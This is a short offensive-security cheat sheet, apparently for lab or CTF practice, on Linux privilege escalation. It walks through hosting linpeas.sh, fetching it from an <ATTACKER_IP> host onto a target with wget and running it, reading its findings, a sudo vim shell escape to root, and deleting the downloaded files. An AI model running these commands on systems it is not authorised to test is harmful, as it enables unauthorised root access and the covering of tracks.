# Linux Privilege Escalation Enumeration: LinPEAS

* **What is LinPEAS?** `linpeas.sh` is an automatic scanning script. It does not hack the system by itself; it checks the Linux machine and highlights weak spots (like bad `sudo` rules, SUID files, cron jobs, or saved passwords) in **Red/Yellow**.
* **When to use:** Run `linpeas.sh` right after getting a normal user shell (`lucky`, `www-data`, etc.) to find a way to become `root`.

---

### Step 1: Start a Web Server on Your Kali Machine
* **Why:** Start a simple Python server in the folder where `linpeas.sh` is saved so the target machine can download it. *(Note: `-d` needs a folder path, not a file name).*

```bash
python3 -m http.server 8000 -d /usr/share/peass/linpeas
```

---

### Step 2: Download and Run LinPEAS on the Target Machine

> **Note — `/tmp` vs `/dev/shm` & Path Rule:**
> * **`/tmp` (First Choice):** Every user can write and run files here. Use this folder first.
> * **`/dev/shm` (RAM Folder):** Files here stay in **RAM** instead of the hard disk, so it is faster and cleaner. Use `/dev/shm` if `/tmp` blocks running scripts (`noexec`).
> * **Path Rule:** Do **not** add `./` before `/tmp/linpeas.sh` because `/tmp/linpeas.sh` is already a full path. Only use `./linpeas.sh` if you first run `cd /tmp` or `cd /dev/shm`.

* **Download `linpeas.sh` into `/tmp`:**
```bash
wget http://<ATTACKER_IP>:8000/linpeas.sh -O /tmp/linpeas.sh
```

* *(Alternative)* **Download `linpeas.sh` into `/dev/shm` (RAM):**
```bash
wget http://<ATTACKER_IP>:8000/linpeas.sh -O /dev/shm/linpeas.sh
```

* **Give run permission to the file:**
```bash
chmod +x /tmp/linpeas.sh
```

* **Run the LinPEAS scan (Full path — no `./` needed):**
```bash
/tmp/linpeas.sh
```

* *(Optional)* **Run LinPEAS and save the result in a text file:**
```bash
/tmp/linpeas.sh | tee /tmp/linpeas_out.txt
```

---

### Step 3: Read the Output (Real Bugs vs. Normal Files)
* **Red Text + Yellow Background:** Most important findings (for example: `(ALL : ALL) NOPASSWD: /usr/bin/vim`). Check these first.
* **Red Text:** Strong hints (unusual SUID files, editable root scripts, or saved passwords/SSH keys).
* **Skip False Alarms:** Every Red/Yellow line does not give `root`. Ignore default Linux tools (like `/usr/bin/dumpcap` with `cap_net_raw`) and focus on custom rules (`sudo` permissions, custom SUID files, or `cap_setuid`).

---

### Step 4: Get Root with GTFOBins & Clean Up

* **Check `sudo` permissions manually:**
```bash
sudo -l
```

* **Run the GTFOBins command to get a `root` shell (`vim` example):**
```bash
sudo /usr/bin/vim -c ':!/bin/bash'
```

* **Check if you are `root`:**
```bash
id
```

* **Clean up (Delete temporary files after getting `root`):**
```bash
rm -f /tmp/linpeas.sh /dev/shm/linpeas.sh
```
